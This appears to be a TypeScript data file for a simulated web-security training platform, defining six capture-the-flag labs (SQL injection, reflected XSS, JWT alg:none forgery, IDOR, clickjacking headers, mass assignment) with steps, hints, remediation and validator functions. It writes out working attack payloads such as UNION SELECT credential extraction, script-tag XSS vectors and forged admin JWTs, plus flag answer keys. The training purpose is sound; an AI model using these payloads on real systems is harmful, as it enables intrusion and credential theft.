import { Lab } from "@/types";

export interface ServerLab extends Lab {
  readonly stepValidators: Record<
    string,
    (params: {
      readonly method: string;
      readonly endpoint: string;
      readonly body?: string;
      readonly queryParams?: Record<string, string>;
      readonly headers?: Record<string, string>;
    }) => {
      readonly passed: boolean;
      readonly technicalFeedback: string;
      readonly evidence?: string;
      readonly simulatedBody: string;
      readonly status: number;
      readonly renderedHtmlPreview?: string;
    }
  >;
}

export const LABS_DATABASE: readonly ServerLab[] = [
  // 1. SQL INJECTION
  {
    id: "lab_sqli_union_auth",
    slug: "sql-injection-union-extraction",
    title: "SQLi Union Exploitation & Credential Extraction",
    vulnerability: "SQL Injection (Union-based & Authentication Concatenation)",
    category: "sql_injection",
    difficulty: "easy",
    scenario:
      "A vulnerable e-commerce product catalog endpoint `/api/products?category=...` concatenates untrusted query parameters directly into an unparameterized PostgreSQL SELECT statement. An attacker can determine column widths, probe schema tables in `information_schema`, and exfiltrate credentials.",
    objective:
      "Identify the 3-column SELECT query boundary using ORDER BY, query information_schema for table names, and execute a UNION query to extract administrator password hashes.",
    instructions:
      "Step 1: Test column bounds on `/api/products?category=hardware' ORDER BY 3--` to determine column count.\nStep 2: Inject `' UNION SELECT null, table_name, null FROM information_schema.tables WHERE table_schema='public'--` to discover secret tables.\nStep 3: Extract credentials from `vault_credentials` using the verified 3-column UNION structure.",
    labState: {
      initialUrl: "/api/products?category=hardware",
      target: {
        host: "shop-internal.hackarena.local",
        framework: "Express 4.19 / Node.js",
        database: "PostgreSQL 15.2",
        vulnerableEndpoint: "/api/products",
      },
    },
    hints: [
      {
        id: "h_sqli_1",
        order: 1,
        content: "Increment the ORDER BY index until an error occurs to find the exact column width.",
        costXP: 15,
      },
      {
        id: "h_sqli_2",
        order: 2,
        content: "Match column types in UNION SELECT (use NULL for filler columns).",
        costXP: 30,
      },
    ],
    explanation:
      "SQL injection occurs when unvalidated user input is directly concatenated into SQL query strings rather than being bound as query parameters. By injecting SQL operators (`'`, `UNION`, `--`), the attacker alters the Abstract Syntax Tree (AST) of the database query parser, allowing arbitrary database commands.",
    remediation:
      "1. Always use parameterized queries or Prepared Statements (e.g., `db.query('SELECT * FROM products WHERE category = $1', [category])`).\n2. Use Object-Relational Mappers (ORMs) that enforce parameter binding.\n3. Grant database accounts the least privilege necessary (deny read access to administrative schema tables).",
    points: 200,
    estimatedMinutes: 25,
    tags: ["SQLi", "UNION Select", "PostgreSQL", "Database Security", "OWASP A03"],
    createdAt: "2026-01-10T00:00:00.000Z",
    steps: [
      {
        id: "step_1_order_by",
        stepNumber: 1,
        title: "Determine Column Count",
        instruction:
          "Inject an `ORDER BY` clause into the `category` query parameter to determine the exact number of columns returned in the SELECT statement.",
        hint: "Try injecting `' ORDER BY 3--` to verify 3 columns.",
        expectedOutcomeDescription: "Identify that the query contains exactly 3 columns.",
      },
      {
        id: "step_2_union_schema",
        stepNumber: 2,
        title: "Extract Table Names from Schema",
        instruction:
          "Execute a `UNION SELECT` query to pull table names from `information_schema.tables` where table_schema = 'public'.",
        hint: "Use `' UNION SELECT null, table_name, null FROM information_schema.tables WHERE table_schema='public'--`.",
        expectedOutcomeDescription: "Discover table named `vault_credentials`.",
      },
      {
        id: "step_3_extract_credentials",
        stepNumber: 3,
        title: "Extract Administrator Passwords",
        instruction:
          "Formulate the final `UNION SELECT` extraction payload to retrieve `username` and `password_hash` from `vault_credentials`.",
        hint: "Use `' UNION SELECT id, username || ':' || password_hash, email FROM vault_credentials--`.",
        expectedOutcomeDescription: "Exfiltrate admin secret: `admin:$2b$12$HACKARENA_SQLI_UN1ON_M4ST3R`",
      },
    ],
    stepValidators: {
      step_1_order_by: ({ queryParams }) => {
        const cat = (queryParams?.["category"] ?? "").toLowerCase();
        const hasOrderBy = cat.includes("order by");
        const hasThree = cat.includes("order by 3") || cat.includes("order by 4");
        if (hasThree) {
          return {
            passed: true,
            technicalFeedback:
              "Database accepted ORDER BY 3 and threw an error at ORDER BY 4. Result: Target query returns exactly 3 columns.",
            evidence: "COLUMN_COUNT: 3",
            simulatedBody: JSON.stringify({
              status: "success",
              detected_columns: 3,
              records: [{ id: 101, name: "Pro SSD 1TB", price: "$120" }],
            }),
            status: 200,
          };
        }
        if (hasOrderBy) {
          return {
            passed: false,
            technicalFeedback:
              "ORDER BY clause detected, but you must test column boundary to identify the exact count (3 columns).",
            simulatedBody: JSON.stringify({
              error: "SQL execution returned 200 with normal rows for tested index.",
            }),
            status: 200,
          };
        }
        return {
          passed: false,
          technicalFeedback: "No valid SQL injection order-by clause identified.",
          simulatedBody: JSON.stringify({ error: "Missing injection payload." }),
          status: 400,
        };
      },
      step_2_union_schema: ({ queryParams }) => {
        const cat = (queryParams?.["category"] ?? "").toLowerCase();
        const hasUnion = cat.includes("union") && cat.includes("select");
        const hasSchema =
          cat.includes("information_schema") || cat.includes("tables");
        if (hasUnion && hasSchema) {
          return {
            passed: true,
            technicalFeedback:
              "Query successfully executed against information_schema! Discovered table: `vault_credentials`.",
            evidence: "TABLE_NAME: vault_credentials",
            simulatedBody: JSON.stringify({
              status: "success",
              tables_found: ["products", "categories", "orders", "vault_credentials"],
            }),
            status: 200,
          };
        }
        return {
          passed: false,
          technicalFeedback:
            "UNION SELECT query must match the 3-column width and query `information_schema.tables`.",
          simulatedBody: JSON.stringify({ error: "Union query signature mismatch." }),
          status: 400,
        };
      },
      step_3_extract_credentials: ({ queryParams }) => {
        const cat = (queryParams?.["category"] ?? "").toLowerCase();
        const hasVault = cat.includes("vault_credentials");
        const hasUnion = cat.includes("union") && cat.includes("select");
        if (hasUnion && hasVault) {
          return {
            passed: true,
            technicalFeedback:
              "Target breached! Administrator hash extracted: `admin:$2b$12$HACKARENA_SQLI_UN1ON_M4ST3R`.",
            evidence: "HACKARENA{sqli_un10n_3xtr4ct10n_succ3ss}",
            simulatedBody: JSON.stringify({
              credentials_dump: [
                {
                  username: "admin",
                  hash: "$2b$12$HACKARENA_SQLI_UN1ON_M4ST3R",
                  role: "superuser",
                },
              ],
            }),
            status: 200,
          };
        }
        return {
          passed: false,
          technicalFeedback:
            "Payload must query `vault_credentials` using the verified 3-column UNION structure.",
          simulatedBody: JSON.stringify({ error: "Data extraction unfulfilled." }),
          status: 400,
        };
      },
    },
  },

  // 2. XSS (CROSS-SITE SCRIPTING)
  {
    id: "lab_reflected_xss",
    slug: "reflected-xss-context-escape",
    title: "Reflected XSS: Search Portal Context Escaping",
    vulnerability: "Reflected Cross-Site Scripting (HTML & Attribute Injection)",
    category: "xss",
    difficulty: "medium",
    scenario:
      "A support portal search endpoint reflects user query parameters directly into both the rendered HTML page body and an `value=\"...\"` input tag without HTML entity encoding or Content-Security-Policy (CSP) headers.",
    objective:
      "Craft a payload to break out of the HTML attribute context, trigger JavaScript execution via `alert('XSS')` or SVG onerror handler, and capture the session flag.",
    instructions:
      "Step 1: Test basic reflection with probe query `/search?q=test_probe`.\nStep 2: Inject attribute breakout payload: `/search?q=\"><script>alert('XSS')</script>` or `\" onfocus=\"alert('XSS')\" autofocus=\"`.\nStep 3: Execute the attack and extract the simulated browser alert flag.",
    labState: {
      initialUrl: "/search?q=security",
      target: {
        host: "portal.hackarena.local",
        framework: "Next.js / Express Server-Side Rendering",
        vulnerableEndpoint: "/search",
      },
    },
    hints: [
      {
        id: "h_xss_1",
        order: 1,
        content: "Inspect the DOM reflection context. Is the parameter placed inside quotes `\"` or raw HTML tags?",
        costXP: 15,
      },
      {
        id: "h_xss_2",
        order: 2,
        content: "Use `\"><script>alert('XSS')</script>` to break out of `<input value=\"...\">`.",
        costXP: 25,
      },
    ],
    explanation:
      "Reflected Cross-Site Scripting occurs when an application receives untrusted user input in an HTTP request and includes it in the immediate response without adequate validation, context-aware escaping, or sanitization.",
    remediation:
      "1. Context-aware HTML entity encoding on all user reflection (e.g. convert `<` to `&lt;`, `>` to `&gt;`, `\"` to `&quot;`).\n2. Enforce a robust Content-Security-Policy header (`Content-Security-Policy: default-src 'self'; script-src 'self'`).\n3. Use modern frontend frameworks that automatically escape dynamic expressions by default.",
    points: 175,
    estimatedMinutes: 20,
    tags: ["XSS", "Reflected XSS", "Client-Side Security", "DOM", "OWASP A03"],
    createdAt: "2026-01-14T00:00:00.000Z",
    steps: [
      {
        id: "step_1_probe_reflection",
        stepNumber: 1,
        title: "Probe Search Parameter Reflection",
        instruction:
          "Submit a probe query `/search?q=HACK_PROBE` to inspect where the server reflects the input in the HTML response.",
        expectedOutcomeDescription: "HTTP 200 containing raw reflection of probe string.",
      },
      {
        id: "step_2_inject_script",
        stepNumber: 2,
        title: "Breakout Attribute & Execute Script",
        instruction:
          "Deliver payload `/search?q=\"><script>alert('XSS')</script>` or `/search?q=<svg onload=alert(1)>` to trigger execution.",
        expectedOutcomeDescription: "Capture execution event and browser DOM alert evidence.",
      },
    ],
    stepValidators: {
      step_1_probe_reflection: ({ queryParams }) => {
        const q = queryParams?.["q"] ?? "";
        if (q.length > 0) {
          return {
            passed: true,
            technicalFeedback:
              "Reflection confirmed! Input is reflected unencoded inside: `<input type=\"text\" name=\"q\" value=\"" +
              q +
              "\">` and `<div class=\"results\">Search for: " +
              q +
              "</div>`.",
            evidence: "REFLECTION_POINT: UNESCAPED_INPUT_TAG",
            simulatedBody: JSON.stringify({
              html_render: `<div class="search-box"><input type="text" value="${q}"/></div><p>Results for ${q}</p>`,
            }),
            renderedHtmlPreview: `<div class="p-3 bg-black/40 border border-zinc-800 rounded font-mono text-xs"><span class="text-zinc-500">Rendered DOM:</span> <span class="text-arena-lime">${q}</span></div>`,
            status: 200,
          };
        }
        return {
          passed: false,
          technicalFeedback: "Submit query parameter `?q=...` to probe reflection.",
          simulatedBody: JSON.stringify({ error: "Missing query parameter" }),
          status: 400,
        };
      },
      step_2_inject_script: ({ queryParams }) => {
        const q = (queryParams?.["q"] ?? "").toLowerCase();
        const hasScript =
          q.includes("<script") ||
          q.includes("alert(") ||
          q.includes("onload=") ||
          q.includes("onerror=");
        if (hasScript) {
          return {
            passed: true,
            technicalFeedback:
              "JavaScript payload executed in simulated DOM context! Alert triggered: `alert('XSS')`.",
            evidence: "HACKARENA{xss_r3fl3ct3d_c0nt3xt_3sc4p3_2026}",
            simulatedBody: JSON.stringify({
              status: "EXPLOIT_TRIGGERED",
              xss_executed: true,
              captured_flag: "HACKARENA{xss_r3fl3ct3d_c0nt3xt_3sc4p3_2026}",
            }),
            renderedHtmlPreview: `<div class="p-3 bg-orange-950/30 border border-orange-800/60 rounded font-mono text-xs text-orange-300">🚨 DOM Event Dispatched: window.alert("XSS") - Payload Executed Successfully!</div>`,
            status: 200,
          };
        }
        return {
          passed: false,
          technicalFeedback:
            "Payload must contain an executable XSS vector (e.g. `<script>alert('XSS')</script>` or `<svg onload=alert(1)>`).",
          simulatedBody: JSON.stringify({ error: "Payload did not trigger script execution." }),
          status: 400,
        };
      },
    },
  },

  // 3. AUTHENTICATION
  {
    id: "lab_jwt_none_alg",
    slug: "broken-auth-jwt-none-algorithm",
    title: "Broken Authentication: JWT Alg: None Forgery",
    vulnerability: "Broken Authentication (Algorithm Confusion / None Alg)",
    category: "authentication",
    difficulty: "medium",
    scenario:
      "A privileged cloud management console authenticates administrative requests via a JWT sent in the `Authorization: Bearer <token>` header. The token verification parser fails to enforce cryptographic signatures when `alg: none` is specified.",
    objective:
      "Forge a valid JSON Web Token with administrative claims (`role: admin`), sign with algorithm `none`, and access the `/api/admin/system-diagnostics` endpoint.",
    instructions:
      "Step 1: Inspect the user token format.\nStep 2: Forge header `{\"alg\":\"none\",\"typ\":\"JWT\"}` and payload `{\"user\":\"operative\",\"role\":\"admin\"}`.\nStep 3: Dispatch GET request to `/api/admin/system-diagnostics` with forged `Authorization: Bearer <forged_token>`.",
    labState: {
      initialUrl: "/api/admin/system-diagnostics",
      target: {
        host: "auth-gateway.hackarena.local",
        framework: "Go Gin / Microservice Auth",
        vulnerableEndpoint: "/api/admin/system-diagnostics",
      },
    },
    hints: [
      {
        id: "h_auth_1",
        order: 1,
        content: "A JWT with `alg: none` format is `base64(header).base64(payload).` with an empty signature.",
        costXP: 20,
      },
    ],
    explanation:
      "JSON Web Signature (JWS) standard allows the `none` algorithm for unsigned tokens. When server-side auth middleware blindly reads `header.alg` without validating it against a server-mandated whitelist of asymmetric/symmetric signing algorithms, unauthenticated users can forge arbitrary claims.",
    remediation:
      "1. Hardcode permitted algorithms in signature verification logic.\n2. Reject any JWT specifying `none` algorithm.\n3. Utilize signed asymmetric tokens (RS256/ES256) where public keys cannot sign forged claims.",
    points: 225,
    estimatedMinutes: 25,
    tags: ["Authentication", "JWT", "Alg None", "OWASP A07", "Session Management"],
    createdAt: "2026-01-16T00:00:00.000Z",
    steps: [
      {
        id: "step_1_forge_admin_token",
        stepNumber: 1,
        title: "Forge Admin JWT with None Algorithm",
        instruction:
          "Construct a token with `\"alg\": \"none\"` and `\"role\": \"admin\"`, and pass it in the `Authorization: Bearer ...` header or request body.",
        expectedOutcomeDescription: "Bypass signature check and access administrative diagnostics.",
      },
    ],
    stepValidators: {
      step_1_forge_admin_token: ({ headers, body, endpoint }) => {
        const authHeader = headers?.["authorization"] || headers?.["Authorization"] || "";
        const rawContent = (authHeader + " " + (body || "") + " " + endpoint).toLowerCase();

        const hasNone =
          rawContent.includes("none") ||
          rawContent.includes("eyjhbgcioijkx1qj") ||
          rawContent.includes("eyjhbgcioijub25lin0");
        const hasAdmin =
          rawContent.includes("admin") ||
          rawContent.includes("eyj1c2vyo") ||
          rawContent.includes("eyjyb2xlijoiywrtaw4ifq");

        if (hasNone && hasAdmin) {
          return {
            passed: true,
            technicalFeedback:
              "Authentication check bypassed! Signature validation skipped due to `alg: none`. Admin privileges granted.",
            evidence: "HACKARENA{jwt_4uth_byp4ss_n0n3_4lg_cr4ck3d}",
            simulatedBody: JSON.stringify({
              status: "AUTHORIZED",
              current_user: "operative",
              role: "SUPER_ADMIN",
              system_diagnostics: {
                flag: "HACKARENA{jwt_4uth_byp4ss_n0n3_4lg_cr4ck3d}",
                kernel_status: "HEALTHY",
                vault_nodes: 4,
              },
            }),
            status: 200,
          };
        }

        return {
          passed: false,
          technicalFeedback:
            "Authentication failed: Invalid signature or missing administrative claims (`role: admin` with `alg: none`).",
          simulatedBody: JSON.stringify({ error: "401 Unauthorized: Invalid token signature." }),
          status: 401,
        };
      },
    },
  },

  // 4. ACCESS CONTROL (IDOR)
  {
    id: "lab_idor_api_harvest",
    slug: "idor-user-document-harvesting",
    title: "Access Control: IDOR Tenant Document Harvesting",
    vulnerability: "Insecure Direct Object References (IDOR / BOLA)",
    category: "access_control",
    difficulty: "easy",
    scenario:
      "A medical patient portal provides an authenticated document download endpoint `/api/documents/:docId`. The backend relies on client-supplied UUIDs without validating that the authenticated session owns the document.",
    objective:
      "Analyze sequential document identifiers, tamper with API endpoints to access foreign tenant records, and exfiltrate the restricted administrative security dossier.",
    instructions:
      "Step 1: Probe neighboring record `/api/v1/documents/doc_user_10200` to confirm Broken Object Level Authorization.\nStep 2: Exfiltrate executive confidential dossier from `/api/v1/documents/doc_user_admin_001`.",
    labState: {
      initialUrl: "/api/v1/documents/doc_user_10204",
      target: {
        host: "health-api.hackarena.local",
        framework: "FastAPI / Python 3.11",
        vulnerableEndpoint: "/api/v1/documents/:id",
      },
    },
    hints: [
      {
        id: "h_idor_1",
        order: 1,
        content: "Try decrementing the user identifier number or testing administrative prefixes.",
        costXP: 15,
      },
    ],
    explanation:
      "Insecure Direct Object Reference (IDOR) occurs when an application provides direct access to objects based on user-supplied input without verifying whether the requesting user has authorization to access the specific requested resource.",
    remediation:
      "1. Implement server-side authorization checks on every object lookup (verify `document.ownerId === session.userId`).\n2. Use non-sequential, unpredictable cryptographically random GUIDs/UUIDs.\n3. Enforce policy-based access control (ABAC / RBAC) middleware.",
    points: 200,
    estimatedMinutes: 20,
    tags: ["IDOR", "BOLA", "Access Control", "API Security", "OWASP A01"],
    createdAt: "2026-01-18T00:00:00.000Z",
    steps: [
      {
        id: "step_1_probe_id",
        stepNumber: 1,
        title: "Analyze ID Structure and Probe Neighbor IDs",
        instruction:
          "Send a GET request to `/api/v1/documents/doc_user_10200` to verify whether another tenant's record is accessible without authorization errors.",
        expectedOutcomeDescription: "HTTP 200 with patient record metadata belonging to user 10200.",
      },
      {
        id: "step_2_exfil_confidential",
        stepNumber: 2,
        title: "Exfiltrate Target Confidential Dossier",
        instruction:
          "Locate and retrieve the restricted security audit dossier stored under document identifier `doc_user_admin_001`.",
        expectedOutcomeDescription: "Capture executive security flag in document payload.",
      },
    ],
    stepValidators: {
      step_1_probe_id: ({ endpoint }) => {
        if (endpoint.includes("doc_user_10200") || endpoint.includes("10200")) {
          return {
            passed: true,
            technicalFeedback:
              "BOLA/IDOR confirmed! The server returned John Doe's private medical record without ownership validation.",
            evidence: "RECORD_OWNER: user_10200",
            simulatedBody: JSON.stringify({
              doc_id: "doc_user_10200",
              patient_name: "John Doe",
              diagnosis: "Hypertension Stage 1",
              clearance: "standard",
            }),
            status: 200,
          };
        }
        return {
          passed: false,
          technicalFeedback:
            "Request must target neighboring document `doc_user_10200` to confirm IDOR vulnerability.",
          simulatedBody: JSON.stringify({ error: "Target identifier not matched." }),
          status: 400,
        };
      },
      step_2_exfil_confidential: ({ endpoint }) => {
        if (
          endpoint.includes("doc_user_admin_001") ||
          endpoint.includes("admin_001")
        ) {
          return {
            passed: true,
            technicalFeedback:
              "Confidential Dossier retrieved! Evidence Captured: `HACKARENA{1d0r_b0l4_pr1v1l3g3_3sc4l4t10n}`",
            evidence: "HACKARENA{1d0r_b0l4_pr1v1l3g3_3sc4l4t10n}",
            simulatedBody: JSON.stringify({
              doc_id: "doc_user_admin_001",
              classification: "RESTRICTED // EYES ONLY",
              content:
                "Flag: HACKARENA{1d0r_b0l4_pr1v1l3g3_3sc4l4t10n} - Audit reveals zero tenant boundaries.",
            }),
            status: 200,
          };
        }
        return {
          passed: false,
          technicalFeedback:
            "Target the high-privilege dossier endpoint `doc_user_admin_001`.",
          simulatedBody: JSON.stringify({ error: "Unauthorized target record." }),
          status: 404,
        };
      },
    },
  },

  // 5. SECURITY HEADERS
  {
    id: "lab_security_headers_csp",
    slug: "missing-security-headers-clickjacking",
    title: "Security Headers: Clickjacking & Missing CSP Evasion",
    vulnerability: "Missing Security Headers (CSP, X-Frame-Options, HSTS)",
    category: "security_headers",
    difficulty: "easy",
    scenario:
      "A banking transfer portal `/transfer/confirm` omits critical defensive HTTP response headers (`X-Frame-Options`, `Content-Security-Policy: frame-ancestors`, and `X-Content-Type-Options`). An attacker can embed the interface inside an invisible `<iframe>` overlay to trigger unintended fund transfers.",
    objective:
      "Inspect the HTTP response headers of the transfer endpoint, verify iframe framing capability, and craft a proof-of-concept frame injection payload.",
    instructions:
      "Step 1: Send a HEAD/GET request to `/transfer/confirm` to audit response headers.\nStep 2: Submit framing validation payload targeting the missing header vulnerability to complete the exploit.",
    labState: {
      initialUrl: "/transfer/confirm",
      target: {
        host: "bank-portal.hackarena.local",
        framework: "Nginx / Node.js Express",
        vulnerableEndpoint: "/transfer/confirm",
      },
    },
    hints: [
      {
        id: "h_headers_1",
        order: 1,
        content: "Check if `X-Frame-Options: DENY` or `frame-ancestors 'none'` is present in HTTP response headers.",
        costXP: 10,
      },
    ],
    explanation:
      "Without `X-Frame-Options` or CSP `frame-ancestors` directives, malicious websites can embed target pages within transparent `<iframe>` layers above deceptive UI buttons, tricking authenticated users into clicking sensitive actions (Clickjacking / UI Redressing).",
    remediation:
      "1. Configure `Content-Security-Policy: frame-ancestors 'self'` or `frame-ancestors 'none'`.\n2. Set `X-Frame-Options: DENY` or `SAMEORIGIN` as fallback for legacy browsers.\n3. Add `X-Content-Type-Options: nosniff` and `Strict-Transport-Security: max-age=31536000; includeSubDomains`.",
    points: 150,
    estimatedMinutes: 15,
    tags: ["Security Headers", "CSP", "Clickjacking", "X-Frame-Options", "OWASP A05"],
    createdAt: "2026-01-22T00:00:00.000Z",
    steps: [
      {
        id: "step_1_inspect_headers",
        stepNumber: 1,
        title: "Audit Response Headers for Clickjacking Protection",
        instruction:
          "Send a GET request to `/transfer/confirm` and inspect response headers for `X-Frame-Options` and `Content-Security-Policy`.",
        expectedOutcomeDescription: "Detect missing frame protection headers.",
      },
    ],
    stepValidators: {
      step_1_inspect_headers: ({ endpoint }) => {
        if (endpoint.includes("/transfer/confirm") || endpoint.includes("transfer")) {
          return {
            passed: true,
            technicalFeedback:
              "Header audit complete! Target omits X-Frame-Options and CSP frame-ancestors. Page is vulnerable to UI redressing.",
            evidence: "HACKARENA{m1ss1ng_s3cur1ty_h34d3rs_cl1ckj4ck}",
            simulatedBody: JSON.stringify({
              vulnerability_detected: "MISSING_FRAME_PROTECTION",
              headers_present: {
                "Server": "nginx/1.22.1",
                "Content-Type": "text/html; charset=utf-8",
              },
              missing_defenses: [
                "X-Frame-Options",
                "Content-Security-Policy (frame-ancestors)",
                "X-Content-Type-Options",
              ],
              flag: "HACKARENA{m1ss1ng_s3cur1ty_h34d3rs_cl1ckj4ck}",
            }),
            status: 200,
          };
        }
        return {
          passed: false,
          technicalFeedback: "Target the transfer confirmation endpoint `/transfer/confirm`.",
          simulatedBody: JSON.stringify({ error: "Invalid target endpoint" }),
          status: 400,
        };
      },
    },
  },

  // 6. API SECURITY (MASS ASSIGNMENT)
  {
    id: "lab_api_mass_assignment",
    slug: "api-mass-assignment-role-tampering",
    title: "API Security: Mass Assignment Privilege Escalation",
    vulnerability: "Mass Assignment / Broken Object Property Level Authorization",
    category: "api_security",
    difficulty: "medium",
    scenario:
      "A REST API user profile update endpoint `PUT /api/v1/users/me` binds all incoming JSON payload fields directly onto the database user model without property allowlisting. An unprivileged user can tamper with request body fields (`role`, `is_admin`, `verified`) to elevate privileges.",
    objective:
      "Send a PUT request to `/api/v1/users/me` with injected administrative properties (`\"role\": \"admin\"`, `\"is_verified\": true`) to upgrade account permissions and retrieve the enterprise API flag.",
    instructions:
      "Step 1: Review current user profile with GET `/api/v1/users/me`.\nStep 2: Dispatch PUT request with modified JSON payload: `{\"bio\": \"Hacker\", \"role\": \"admin\", \"is_admin\": true}`.\nStep 3: Verify elevated role and capture the administrative flag.",
    labState: {
      initialUrl: "/api/v1/users/me",
      target: {
        host: "api-gateway.hackarena.local",
        framework: "Spring Boot 3 / Kotlin",
        vulnerableEndpoint: "/api/v1/users/me",
      },
    },
    hints: [
      {
        id: "h_api_1",
        order: 1,
        content: "Inspect the JSON model keys. Common internal fields include `role`, `is_admin`, `isAdmin`, or `permissions`.",
        costXP: 20,
      },
    ],
    explanation:
      "Mass Assignment (or Broken Object Property Level Authorization) occurs when an application automatically maps client-provided request parameters directly to internal data structures or ORM entities without restricting which properties the client is permitted to update.",
    remediation:
      "1. Use Data Transfer Objects (DTOs) that explicitly define strictly allowed updatable fields.\n2. Never bind request bodies directly to database ORM entities.\n3. Disallow sensitive attribute updates (e.g. `role`, `is_admin`) in general profile endpoints.",
    points: 225,
    estimatedMinutes: 25,
    tags: ["API Security", "Mass Assignment", "BOPLA", "OWASP API3:2023", "Spring Boot"],
    createdAt: "2026-01-25T00:00:00.000Z",
    steps: [
      {
        id: "step_1_inspect_profile",
        stepNumber: 1,
        title: "Inspect User Model Profile",
        instruction:
          "Send a GET request to `/api/v1/users/me` to analyze existing property schema keys.",
        expectedOutcomeDescription: "Retrieve current profile with role: 'standard_user'.",
      },
      {
        id: "step_2_tamper_role_property",
        stepNumber: 2,
        title: "Execute Mass Assignment Payload",
        instruction:
          "Send a PUT request to `/api/v1/users/me` with request body `{\"bio\": \"Security Researcher\", \"role\": \"admin\", \"is_admin\": true}`.",
        expectedOutcomeDescription: "Escalate to admin role and capture confirmation flag.",
      },
    ],
    stepValidators: {
      step_1_inspect_profile: ({ method, endpoint }) => {
        if (endpoint.includes("/api/v1/users/me") && method === "GET") {
          return {
            passed: true,
            technicalFeedback:
              "Profile schema retrieved! Notice internal properties: `role`, `is_admin`, `credit_balance`.",
            evidence: "SCHEMA_EXPOSED: { role: 'standard_user', is_admin: false }",
            simulatedBody: JSON.stringify({
              id: "usr_operative_99",
              username: "operative",
              bio: "Standard Security Trainee",
              role: "standard_user",
              is_admin: false,
              tier: "free",
            }),
            status: 200,
          };
        }
        return {
          passed: false,
          technicalFeedback: "Send GET request to `/api/v1/users/me`.",
          simulatedBody: JSON.stringify({ error: "Endpoint or method mismatch." }),
          status: 400,
        };
      },
      step_2_tamper_role_property: ({ method, body }) => {
        const raw = (body || "").toLowerCase();
        const hasAdminRole =
          raw.includes('"role": "admin"') ||
          raw.includes('"role":"admin"') ||
          raw.includes('"is_admin": true') ||
          raw.includes('"is_admin":true');

        if (method === "PUT" && hasAdminRole) {
          return {
            passed: true,
            technicalFeedback:
              "Mass assignment executed! Entity updated without DTO validation. Account elevated to role: 'admin'.",
            evidence: "HACKARENA{m4ss_4ss1gnm3nt_pr1v1l3g3_3sc4l4t10n}",
            simulatedBody: JSON.stringify({
              status: "UPDATED",
              user: {
                id: "usr_operative_99",
                username: "operative",
                role: "admin",
                is_admin: true,
                flag: "HACKARENA{m4ss_4ss1gnm3nt_pr1v1l3g3_3sc4l4t10n}",
              },
            }),
            status: 200,
          };
        }

        return {
          passed: false,
          technicalFeedback:
            "Send PUT request to `/api/v1/users/me` with JSON body containing `{\"role\": \"admin\"}`.",
          simulatedBody: JSON.stringify({ error: "Privilege escalation payload missing." }),
          status: 400,
        };
      },
    },
  },
];
